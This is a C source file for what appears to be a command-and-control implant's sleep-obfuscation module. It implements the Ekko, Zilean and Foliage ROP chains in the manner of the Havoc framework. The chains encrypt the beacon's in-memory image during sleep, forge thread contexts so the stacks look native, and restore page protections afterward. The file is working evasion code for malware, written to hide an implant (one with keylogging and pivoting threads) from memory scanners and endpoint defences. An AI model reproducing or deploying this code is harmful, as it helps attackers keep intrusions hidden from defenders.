/* ROP sleep techniques - see sleep_rop.h.
 *
 * Chain shape (encrypted), per Havoc's TimerObf/FoliageObf:
 *   gate wait -> VirtualProtect(RW) -> encrypt -> timed wait (the
 *   sleep itself) -> decrypt -> per-section protection restore ->
 *   terminal signal. With the build's mask mode "none" the chain is
 *   just gate -> sleep -> terminal signal: the wait still rides the
 *   delivery thread, the image stays readable.
 *
 * The cipher follows the build's mask axis: rc4 runs the external
 * SystemFunction032 over two ranges straddling the recovery helper's
 * pages; xor/aes/chacha20/salsa20 run the in-image cipher pass over
 * the whole image (the pass carries its own exclusion hole covering
 * the recovery helper AND the cipher module's in-window code, and
 * resets its counter on entry, so one step per direction suffices).
 *
 * Every step is a copy of a context captured ON the delivery thread
 * (so the forged stacks look native), delivered by the method's
 * mechanism:
 *
 *   ekko    win32 timer queue - one CreateTimerQueueTimer per step,
 *           staggered due times; the queue's single thread runs them
 *           in order (Ekko / Havoc TimerObf EKKO).
 *   zilean  RtlRegisterWait timeout callbacks against a never-
 *           signaled event (Havoc TimerObf ZILEAN).
 *   foliage user APCs queued on a fresh suspended thread; each step
 *           returns into NtTestAlert, which delivers the next queued
 *           step (Havoc FoliageObf).
 *
 * The beacon parks in NtSignalAndWaitForSingleObject: it signals the
 * chain's gate and waits for its completion (an event for ekko/zilean,
 * the chain thread's handle for foliage) in one atomic call.
 *
 * All chain data - forged CONTEXTs, the cipher context (key, sbox,
 * schedule), the RC4 key and the USTRING descriptors - lives on the
 * BEACON's stack: outside the image, and alive for as long as the
 * beacon is parked.
 *
 * A timer/wait registration that fails mid-chain leaves a partially-
 * run chain behind; the recovery helper (mask_recover, inside the
 * exclusion hole) undoes it with the cached call targets only.
 */

#include "sleep_rop.h"

#include "pic_api.h"
#include "sleep_cipher.h"
#include "sleep_mask.h"
#include "util.h"

#include <stdint.h>
#include <stdlib.h> /* rand(): the implant-local PRNG (pic_mem.c) */
#include <string.h>

#if defined(_M_X64)

#define ROP_MAX_STEPS    24        /* gate+VP+2*enc+sleep+2*dec+N*restore+term */
#define ROP_MAX_SECTIONS 16        /* restore steps the chain can carry */
#define ROP_STEP_STACK   ((uintptr_t)0x1000) /* foliage per-step descent */
#define ROP_CHAIN_STACK  (0x1000 * 32)       /* foliage chain-thread stack */
#define ROP_PAGE_SIZE    0x1000u

/* Step layout of the encrypted chain (rop_build), fixed indices.
 *
 * External rc4 cipher (pass_mode == 0):
 *   [0] gate WSO(h_gate, INFINITE)
 *   [1] VirtualProtect(base, size, RW)
 *   [2] Sys032 encrypt rng_a      [3] Sys032 encrypt rng_b
 *   [4] sleep WSO(h_proc, ms)
 *   [5] Sys032 decrypt rng_a      [6] Sys032 decrypt rng_b
 *   [7..] per-section VirtualProtect restore
 *   [last] terminal signal (SetEvent h_done / ExitThread)
 *
 * In-image cipher (pass_mode == 1; xor/aes/chacha20/salsa20 - the
 * pass carries the exclusion hole itself, so one step per direction
 * covers the whole image):
 *   [0] gate WSO(h_gate, INFINITE)
 *   [1] VirtualProtect(base, size, RW)
 *   [2] mask_cipher_pass encrypt (whole image)
 *   [3] sleep WSO(h_proc, ms)
 *   [4] mask_cipher_pass decrypt
 *   [5..] per-section VirtualProtect restore
 *   [last] terminal signal
 * The recovery flags below index into these layouts. */

typedef struct {
    /* delivery handles */
    HANDLE h_gate; /* beacon signals it, then parks (Havoc EvntStart) */
    HANDLE h_done; /* terminal step signals it (Havoc EvntDelay) */
    /* chain data - beacon stack, outside the masked image */
    int pass_mode;          /* 1: in-image cipher pass; 0: external rc4 */
    uint8_t key[16];        /* rc4 path key */
    sleep_ustring rng_a;   /* rc4: image base .. recovery-helper hole */
    sleep_ustring rng_b;   /* rc4: recovery-helper hole .. image end   */
    sleep_ustring key_us;
    sleep_cipher_ctx cipher; /* in-image cipher state (pass modes) */
    DWORD dummy_protect;   /* VirtualProtect old-protect scratch */
    HANDLE h_proc;         /* process pseudo-handle: the timed-wait sleep */
    uint8_t *img_base;
    size_t img_size;
    DWORD sleep_ms;
    /* Cached EXTERNAL call targets: the api table lives inside the
     * image, and the recovery helper must run while parts of it are
     * still encrypted. Types mirror the table fields exactly. */
    BOOL   (WINAPI *w_vprot)(LPVOID, SIZE_T, DWORD, PDWORD);
    pfn_SystemFunction032 w_sys032;
    /* Cached in-image cipher pass (pass modes): the chain steps and
     * the recovery helper call it while the image is encrypted, so
     * its pages are inside the exclusion hole (rop_chain_init). */
    void (*w_pass)(sleep_cipher_ctx *, uint8_t *, size_t);
    /* Protection-restore plan, baked while the image is readable. */
    sleep_section_restore secs[ROP_MAX_SECTIONS];
    int nsecs;
    CONTEXT steps[ROP_MAX_STEPS];
    int n_steps;
} rop_chain;

static void mask_recover(rop_chain *c, int dec, int dec_b, int restore);

/* One step: a fresh copy of the captured context with Rip/args baked
 * (the captured register values are delivery-thread noise; the step
 * only uses what is set here). */
static CONTEXT *rop_step(rop_chain *c, const CONTEXT *cap, uintptr_t rip)
{
    CONTEXT *s = &c->steps[c->n_steps++];
    memcpy(s, cap, sizeof(CONTEXT));
    s->ContextFlags = CONTEXT_FULL;
    s->Rip = rip;
    s->Rcx = s->Rdx = s->R8 = s->R9 = 0;
    return s;
}

/* Key/cipher context, descriptors, image range, section plan for the
 * build's mask mode. 0 when the image cannot be located or its section
 * table is unreadable. */
static int rop_chain_init(rop_chain *c, DWORD ms, int mode)
{
    memset(c, 0, sizeof(*c));
    c->w_vprot  = api.VirtualProtect;
    c->w_sys032 = api.SystemFunction032;
    c->h_proc   = api.GetCurrentProcess();
    c->sleep_ms = ms;
    if (!sleep_image_locate(&c->img_base, &c->img_size)) {
        return 0;
    }
    /* Manual-testing aid: the image base the chain will encrypt (debug
     * builds only; %u keeps the print correct on x86 varargs). */
    debug_log("sleep obf: implant image %p size %u", (void *)c->img_base,
              (unsigned)c->img_size);
    c->nsecs = sleep_section_plan(c->img_base, c->secs, ROP_MAX_SECTIONS);
    if (c->nsecs == 0) {
        return 0; /* the chain could not restore protections afterwards */
    }
    if (mode == SLEEP_MASK_NONE) {
        return 1; /* bare chain: no cipher at all */
    }
    if (mode == SLEEP_MASK_RC4) {
        /* External cipher: the ranges straddle the recovery helper's
         * pages - two pages below it, through two above (over-
         * exclusion only leaves a few extra pages plaintext - same
         * recipe as the simple-technique mask engine). The helper is
         * the one piece of image code that can still run when a
         * partially-queued chain has to be undone. */
        for (int i = 0; i < 16; i++) {
            c->key[i] = (uint8_t)(rand() >> 8);
        }
        c->key_us.Length = c->key_us.MaximumLength = sizeof(c->key);
        c->key_us.Buffer = c->key;
        uintptr_t eng = (uintptr_t)(void *)mask_recover;
        uintptr_t lo = (eng - 2 * ROP_PAGE_SIZE) & ~(uintptr_t)(ROP_PAGE_SIZE - 1);
        uintptr_t hi = (eng + 3 * ROP_PAGE_SIZE - 1) &
                       ~(uintptr_t)(ROP_PAGE_SIZE - 1);
        uintptr_t base = (uintptr_t)c->img_base;
        uintptr_t end  = base + c->img_size;
        if (lo < base) {
            lo = base;
        }
        if (hi > end) {
            hi = end;
        }
        c->rng_a.Length = c->rng_a.MaximumLength = (DWORD)(lo - base);
        c->rng_a.Buffer = c->img_base;
        c->rng_b.Length = c->rng_b.MaximumLength = (DWORD)(end - hi);
        c->rng_b.Buffer = (uint8_t *)hi;
        return 1;
    }
    /* In-image cipher modes (xor/aes/chacha20/salsa20): the pass runs
     * on the delivery thread INSIDE the window, so the exclusion hole
     * must cover the recovery helper AND the cipher module's
     * in-window code. One pass step per direction carries the whole
     * image; the hole rides in the context. */
    c->pass_mode = 1;
    c->w_pass = mask_cipher_pass;
    sleep_cipher_init(&c->cipher, mode);
    sleep_cipher_exclusion((uintptr_t)(void *)mask_recover, c->img_base,
                           c->img_size, &c->cipher.hole_lo,
                           &c->cipher.hole_hi);
    return 1;
}

/* Builds the shared step sequence (everything except the method-
 * specific terminal step, which each delivery appends). */
static void rop_build(rop_chain *c, const CONTEXT *cap, int encrypt)
{
    CONTEXT *s;

    /* gate: released by the beacon's signal-and-park */
    s = rop_step(c, cap, (uintptr_t)api.WaitForSingleObject);
    s->Rcx = (uintptr_t)c->h_gate;
    s->Rdx = INFINITE;

    if (encrypt) {
        /* whole image -> writable */
        s = rop_step(c, cap, (uintptr_t)api.VirtualProtect);
        s->Rcx = (uintptr_t)c->img_base;
        s->Rdx = (uintptr_t)c->img_size;
        s->R8 = PAGE_READWRITE;
        s->R9 = (uintptr_t)&c->dummy_protect;

        if (c->pass_mode) {
            /* In-image cipher: one pass step per direction over the
             * whole image. The pass carries the exclusion hole and
             * resets its counter on entry, so the decrypt call is the
             * exact inverse of the encrypt call. */
            s = rop_step(c, cap, (uintptr_t)c->w_pass);
            s->Rcx = (uintptr_t)&c->cipher;
            s->Rdx = (uintptr_t)c->img_base;
            s->R8 = c->img_size;

            /* the sleep itself: a timed wait on the process handle */
            s = rop_step(c, cap, (uintptr_t)api.WaitForSingleObject);
            s->Rcx = (uintptr_t)c->h_proc;
            s->Rdx = c->sleep_ms;

            /* decrypt (symmetric: the same call encrypts) */
            s = rop_step(c, cap, (uintptr_t)c->w_pass);
            s->Rcx = (uintptr_t)&c->cipher;
            s->Rdx = (uintptr_t)c->img_base;
            s->R8 = c->img_size;
        } else {
            /* RC4 encrypt, split around the recovery helper's pages */
            s = rop_step(c, cap, (uintptr_t)api.SystemFunction032);
            s->Rcx = (uintptr_t)&c->rng_a;
            s->Rdx = (uintptr_t)&c->key_us;
            s = rop_step(c, cap, (uintptr_t)api.SystemFunction032);
            s->Rcx = (uintptr_t)&c->rng_b;
            s->Rdx = (uintptr_t)&c->key_us;

            /* the sleep itself: a timed wait on the process handle */
            s = rop_step(c, cap, (uintptr_t)api.WaitForSingleObject);
            s->Rcx = (uintptr_t)c->h_proc;
            s->Rdx = c->sleep_ms;

            /* RC4 decrypt (symmetric: the same call encrypts) */
            s = rop_step(c, cap, (uintptr_t)api.SystemFunction032);
            s->Rcx = (uintptr_t)&c->rng_a;
            s->Rdx = (uintptr_t)&c->key_us;
            s = rop_step(c, cap, (uintptr_t)api.SystemFunction032);
            s->Rcx = (uintptr_t)&c->rng_b;
            s->Rdx = (uintptr_t)&c->key_us;
        }

        /* per-section protection restore: back the way the loader left
         * the image (the pre-chain VirtualProtect made it all RW) */
        for (int i = 0; i < c->nsecs; i++) {
            s = rop_step(c, cap, (uintptr_t)api.VirtualProtect);
            s->Rcx = (uintptr_t)c->secs[i].addr;
            s->Rdx = (uintptr_t)c->secs[i].size;
            s->R8 = c->secs[i].protect;
            s->R9 = (uintptr_t)&c->dummy_protect;
        }
    } else {
        /* no encryption: the chain still moves the wait off-thread */
        s = rop_step(c, cap, (uintptr_t)api.WaitForSingleObject);
        s->Rcx = (uintptr_t)c->h_proc;
        s->Rdx = c->sleep_ms;
    }
}

/* Bounded wait for the capture-completion event + sanity check on the
 * captured context (a zero context would forge NtContinue to Rip 0). */
static int rop_capture_ready(HANDLE h_cap, const CONTEXT *cap)
{
    return api.WaitForSingleObject(h_cap, 5000) == WAIT_OBJECT_0 &&
           cap->Rip != 0 && cap->Rsp != 0;
}

/* Manual image repair after a chain that ran only partway (a timer/
 * wait registration failed after earlier steps were already queued).
 * This helper's own pages are inside the exclusion hole, so it runs
 * while the rest of the image is still encrypted; it touches only
 * stack-resident chain data and the cached call targets - no
 * memset/memcpy/section-table reads (those are image code/data).
 *
 * dec/dec_b: undo the cipher steps that ran without their inverse
 * (rop_recover_flags decides which, per chain layout). The two RC4
 * ranges are INDEPENDENT: rng_a's decrypt can have run (dec clear)
 * while rng_b's has not (dec_b set) - nesting dec_b under dec left
 * rng_b encrypted and the next cycle executed ciphertext. The
 * in-image pass is symmetric and counter-resetting, so one call over
 * the whole image inverts whatever the encrypt step did. */
static __attribute__((noinline)) void
mask_recover(rop_chain *c, int dec, int dec_b, int restore)
{
    if (c->pass_mode) {
        if (dec) {
            c->w_pass(&c->cipher, c->img_base, c->img_size);
        }
    } else {
        if (dec) {
            c->w_sys032(&c->rng_a, &c->key_us);
        }
        if (dec_b) {
            c->w_sys032(&c->rng_b, &c->key_us);
        }
    }
    if (restore) {
        for (int i = 0; i < c->nsecs; i++) {
            c->w_vprot((LPVOID)c->secs[i].addr, c->secs[i].size,
                       c->secs[i].protect, &c->dummy_protect);
        }
    }
}

/* Recovery flags for a chain that ran only its queued prefix: undo
 * exactly the cipher steps that ran without their inverse, and always
 * finish the (idempotent) protection restore once VirtualProtect ran.
 * Indices per the step-layout comment above rop_chain. */
static void rop_recover_flags(const rop_chain *c, int ran, int *dec,
                              int *dec_b, int *restore)
{
    *restore = ran >= 2; /* VirtualProtect ran; restores are idempotent */
    if (c->pass_mode) {
        /* [2] encrypt ran, [4] decrypt did not: ran in {3, 4} */
        *dec = ran >= 3 && ran < 5;
        *dec_b = 0;
    } else {
        /* [2]/[3] encryptions ran, [5]/[6] decryptions did not */
        *dec = ran >= 3 && ran < 6;
        *dec_b = ran >= 4 && ran < 7;
    }
}

/* ------------------------------------------------------------------ */
/* ekko: win32 timer queue                                             */
/* ------------------------------------------------------------------ */

static int rop_ekko(DWORD ms, int mode)
{
    int encrypt = mode != SLEEP_MASK_NONE;
    if (!api.CreateTimerQueue || !api.CreateTimerQueueTimer ||
        !api.DeleteTimerQueueEx || !api.RtlCaptureContext ||
        !api.NtContinue || !api.NtSignalAndWaitForSingleObject ||
        !api.WaitForSingleObject || !api.SetEvent ||
        !api.GetCurrentProcess || !api.VirtualProtect) {
        return 0;
    }
    if (mode == SLEEP_MASK_RC4 && !api.SystemFunction032) {
        return 0;
    }

    rop_chain c;
    CONTEXT cap;
    HANDLE h_cap = NULL, h_queue = NULL;
    int ok = 0, queued = 0;
    memset(&cap, 0, sizeof(cap));

    if (!rop_chain_init(&c, ms, mode)) {
        return 0;
    }
    c.h_gate = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    c.h_done = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    h_cap = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    h_queue = api.CreateTimerQueue();
    if (!c.h_gate || !c.h_done || !h_cap || !h_queue) {
        goto done;
    }

    /* Capture the timer-queue thread's context: timer 1 runs
     * RtlCaptureContext ON that thread; timer 2 (strictly later due
     * time - same-due-time FIFO is not assumed) signals completion. */
    HANDLE t = NULL;
    if (!api.CreateTimerQueueTimer(&t, h_queue,
            (WAITORTIMERCALLBACK)(void *)api.RtlCaptureContext, &cap,
            0, 0, WT_EXECUTEINTIMERTHREAD) ||
        !api.CreateTimerQueueTimer(&t, h_queue,
            (WAITORTIMERCALLBACK)(void *)api.SetEvent, h_cap,
            10, 0, WT_EXECUTEINTIMERTHREAD) ||
        !rop_capture_ready(h_cap, &cap)) {
        goto done;
    }

    rop_build(&c, &cap, encrypt);
    /* terminal step: signal the beacon's park */
    {
        CONTEXT *s = rop_step(&c, &cap, (uintptr_t)api.SetEvent);
        s->Rcx = (uintptr_t)c.h_done;
    }
    /* Ekko/Havoc geometry: every step's stack sits 8 bytes below the
     * captured one - the alignment that makes the step's return land
     * on the dispatcher's callback return address. */
    for (int i = 0; i < c.n_steps; i++) {
        c.steps[i].Rsp -= 8;
    }

    /* Queue: staggered due times keep order on the queue's single
     * thread (a step that blocks - the sleep - delays the rest). */
    for (int i = 0; i < c.n_steps; i++) {
        if (!api.CreateTimerQueueTimer(&t, h_queue,
                (WAITORTIMERCALLBACK)(void *)api.NtContinue, &c.steps[i],
                (DWORD)(i + 1) * 100, 0, WT_EXECUTEINTIMERTHREAD)) {
            break;
        }
        queued++;
    }
    if (queued != c.n_steps) {
        /* Registration failed mid-chain. The queued prefix cannot be
         * cancelled, so drain it: signal the gate, then let
         * DeleteTimerQueueEx run every queued step synchronously.
         * Whatever ran is repaired by hand afterwards (rop_recover_
         * flags index the step layout per chain mode). */
        int dec, dec_b, restore;
        api.SetEvent(c.h_gate);
        api.DeleteTimerQueueEx(h_queue, NULL);
        h_queue = NULL;
        if (encrypt) {
            rop_recover_flags(&c, queued, &dec, &dec_b, &restore);
            mask_recover(&c, dec, dec_b, restore);
        }
        goto done;
    }

    /* Park: signal the gate and wait for the chain's completion in
     * one atomic call. The image is encrypted by the time the chain
     * runs; the beacon executes no image code until it is restored. */
    api.NtSignalAndWaitForSingleObject(c.h_gate, c.h_done, FALSE, NULL);
    ok = 1;

done:
    if (h_queue) {
        /* Success path: the terminal step already ran; this reaps the
         * queue synchronously and releases it. */
        api.DeleteTimerQueueEx(h_queue, NULL);
    }
    if (c.h_gate) {
        api.CloseHandle(c.h_gate);
    }
    if (c.h_done) {
        api.CloseHandle(c.h_done);
    }
    if (h_cap) {
        api.CloseHandle(h_cap);
    }
    memset(&c, 0, sizeof(c)); /* scrub key + descriptors */
    return ok;
}

/* ------------------------------------------------------------------ */
/* zilean: RtlRegisterWait timeouts                                    */
/* ------------------------------------------------------------------ */

static int rop_zilean(DWORD ms, int mode)
{
    int encrypt = mode != SLEEP_MASK_NONE;
    if (!api.RtlRegisterWait || !api.RtlUnregisterWait ||
        !api.RtlCaptureContext || !api.NtContinue ||
        !api.NtSignalAndWaitForSingleObject || !api.WaitForSingleObject ||
        !api.SetEvent || !api.GetCurrentProcess || !api.VirtualProtect) {
        return 0;
    }
    if (mode == SLEEP_MASK_RC4 && !api.SystemFunction032) {
        return 0;
    }

    rop_chain c;
    CONTEXT cap;
    HANDLE h_wait = NULL, h_cap = NULL;
    HANDLE waits[2 + ROP_MAX_STEPS];
    int nwaits = 0;
    int ok = 0;
    memset(&cap, 0, sizeof(cap));
    memset(waits, 0, sizeof(waits));

    if (!rop_chain_init(&c, ms, mode)) {
        return 0;
    }
    c.h_gate = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    c.h_done = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    h_cap = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    /* Havoc's zilean choreography: the registered waits target this
     * event, which is NEVER signaled - the callbacks fire on their
     * timeouts instead. */
    h_wait = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    if (!c.h_gate || !c.h_done || !h_cap || !h_wait) {
        goto done;
    }

    /* capture + completion signal as timeout-driven registered waits */
    if (!api.RtlRegisterWait(&waits[nwaits], h_wait,
            (WAITORTIMERCALLBACK)(void *)api.RtlCaptureContext, &cap,
            10, WT_EXECUTEONLYONCE | WT_EXECUTEINWAITTHREAD)) {
        goto done;
    }
    nwaits++;
    if (!api.RtlRegisterWait(&waits[nwaits], h_wait,
            (WAITORTIMERCALLBACK)(void *)api.SetEvent, h_cap,
            20, WT_EXECUTEONLYONCE | WT_EXECUTEINWAITTHREAD)) {
        goto done;
    }
    nwaits++;
    if (!rop_capture_ready(h_cap, &cap)) {
        goto done;
    }

    rop_build(&c, &cap, encrypt);
    {
        CONTEXT *s = rop_step(&c, &cap, (uintptr_t)api.SetEvent);
        s->Rcx = (uintptr_t)c.h_done;
    }
    for (int i = 0; i < c.n_steps; i++) {
        c.steps[i].Rsp -= 8; /* same dispatcher geometry as ekko */
    }

    int registered = 0;
    for (int i = 0; i < c.n_steps; i++) {
        if (!api.RtlRegisterWait(&waits[nwaits], h_wait,
                (WAITORTIMERCALLBACK)(void *)api.NtContinue, &c.steps[i],
                (DWORD)(i + 1) * 100,
                WT_EXECUTEONLYONCE | WT_EXECUTEINWAITTHREAD)) {
            break;
        }
        registered++;
        nwaits++;
    }
    if (registered != c.n_steps) {
        /* Registration failed mid-chain. Unlike ekko there is no
         * synchronous drain: let the registered prefix run (do NOT
         * unregister it - a running gate step would then stall
         * RtlUnregisterWait against an unsignaled gate), bounded by
         * the longest the prefix can take: staggered dues plus the
         * sleep step if it made it in (index 4 in the rc4 layout,
         * index 3 in the in-image-cipher layout). */
        int sleep_ran = c.pass_mode ? registered >= 4 : registered >= 5;
        int dec, dec_b, restore;
        api.SetEvent(c.h_gate);
        DWORD bound = (DWORD)registered * 100 + (sleep_ran ? ms : 0) + 2000;
        api.WaitForSingleObject(c.h_done, bound);
        if (encrypt) {
            rop_recover_flags(&c, registered, &dec, &dec_b, &restore);
            mask_recover(&c, dec, dec_b, restore);
        }
        goto done; /* done: unregisters every wait (all fired) */
    }

    api.NtSignalAndWaitForSingleObject(c.h_gate, c.h_done, FALSE, NULL);
    ok = 1;

done:
    for (int i = 0; i < nwaits; i++) {
        if (waits[i]) {
            api.RtlUnregisterWait(waits[i]);
        }
    }
    if (c.h_gate) {
        api.CloseHandle(c.h_gate);
    }
    if (c.h_done) {
        api.CloseHandle(c.h_done);
    }
    if (h_cap) {
        api.CloseHandle(h_cap);
    }
    if (h_wait) {
        api.CloseHandle(h_wait);
    }
    memset(&c, 0, sizeof(c));
    return ok;
}

/* ------------------------------------------------------------------ */
/* foliage: user APCs on a fresh thread                                */
/* ------------------------------------------------------------------ */

static int rop_foliage(DWORD ms, int mode)
{
    int encrypt = mode != SLEEP_MASK_NONE;
    if (!api.CreateThread || !api.GetThreadContext ||
        !api.NtQueueApcThread || !api.NtTestAlert ||
        !api.NtAlertResumeThread || !api.NtContinue ||
        !api.NtSignalAndWaitForSingleObject || !api.ExitThread ||
        !api.TerminateThread || !api.WaitForSingleObject ||
        !api.GetCurrentProcess || !api.VirtualProtect) {
        return 0;
    }
    if (mode == SLEEP_MASK_RC4 && !api.SystemFunction032) {
        return 0;
    }

    rop_chain c;
    CONTEXT cap;
    HANDLE h_thread = NULL;
    int ok = 0, queued = 0;
    memset(&cap, 0, sizeof(cap));
    cap.ContextFlags = CONTEXT_FULL;

    if (!rop_chain_init(&c, ms, mode)) {
        return 0;
    }
    c.h_gate = api.CreateEventA(NULL, FALSE, FALSE, NULL);
    if (!c.h_gate) {
        goto done;
    }

    /* A fresh suspended thread whose INITIAL context the chain forges
     * from: its untouched stack (committed up front) is the chain's
     * scratch space. The start routine is a fallback that never
     * meaningfully runs - the queued APCs are delivered at thread
     * start, before it. */
    DWORD tid = 0;
    h_thread = api.CreateThread(NULL, ROP_CHAIN_STACK,
        (LPTHREAD_START_ROUTINE)(void *)api.NtTestAlert, NULL,
        CREATE_SUSPENDED, &tid);
    if (!h_thread || !api.GetThreadContext(h_thread, &cap) ||
        cap.Rsp == 0) {
        if (h_thread) {
            api.TerminateThread(h_thread, 0);
            h_thread = NULL;
        }
        goto done;
    }

    rop_build(&c, &cap, encrypt);
    /* terminal step: leave the thread (its exit signals the park) */
    {
        CONTEXT *s = rop_step(&c, &cap, (uintptr_t)api.ExitThread);
        s->Rcx = 0;
    }
    /* Havoc's foliage geometry: each step gets its own 4 KB stack
     * slice, descending (first step deepest), and the slot at its Rsp
     * holds NtTestAlert - when the step returns, the alert delivery
     * runs the NEXT queued step's NtContinue. */
    for (int i = 0; i < c.n_steps; i++) {
        c.steps[i].Rsp -= ROP_STEP_STACK * (uintptr_t)(c.n_steps - i);
        *(uintptr_t *)c.steps[i].Rsp = (uintptr_t)api.NtTestAlert;
    }

    /* Queue the APCs (NtContinue with Alertable=FALSE via Arg1 -
     * Havoc queues exactly (hThread, NtContinue, &Rop[i], FALSE,
     * NULL), so the CONTEXT rides in the ApcContext slot). */
    for (int i = 0; i < c.n_steps; i++) {
        if (api.NtQueueApcThread(h_thread,
                (pfn_apc_routine)(void *)api.NtContinue, &c.steps[i],
                (PVOID)FALSE, NULL) != 0) {
            break;
        }
        queued++;
    }
    if (queued != c.n_steps) {
        /* The thread is still suspended: nothing has run, the image
         * was never touched. Kill it. */
        api.TerminateThread(h_thread, 0);
        h_thread = NULL;
        goto done;
    }

    /* Resume + alert: APCs are delivered at thread start. */
    api.NtAlertResumeThread(h_thread, NULL);

    /* Park: signal the gate, wait for the chain thread to exit. */
    api.NtSignalAndWaitForSingleObject(c.h_gate, h_thread, FALSE, NULL);
    ok = 1;

done:
    if (h_thread) {
        api.CloseHandle(h_thread);
    }
    if (c.h_gate) {
        api.CloseHandle(c.h_gate);
    }
    memset(&c, 0, sizeof(c));
    return ok;
}

/* ------------------------------------------------------------------ */
/* dispatch                                                            */
/* ------------------------------------------------------------------ */

int sleep_rop_run(int method, DWORD ms, int mode)
{
    /* A background thread (pivot reader / keylog) may be running image
     * code right now: drop to the unencrypted chain - the wait still
     * rides the delivery thread, the image stays readable. */
    if (mode != SLEEP_MASK_NONE && sleep_mask_busy()) {
        mode = SLEEP_MASK_NONE;
    }
    switch (method) {
    case SLEEP_ROP_EKKO:
        return rop_ekko(ms, mode);
    case SLEEP_ROP_ZILEAN:
        return rop_zilean(ms, mode);
    case SLEEP_ROP_FOLIAGE:
        return rop_foliage(ms, mode);
    }
    return 0;
}

#else /* !x64: the CONTEXT/NtContinue machinery is 64-bit */

int sleep_rop_run(int method, DWORD ms, int mode)
{
    (void)method;
    (void)ms;
    (void)mode;
    return 0; /* sleep.c falls back to the masked/plain win32 wait */
}

#endif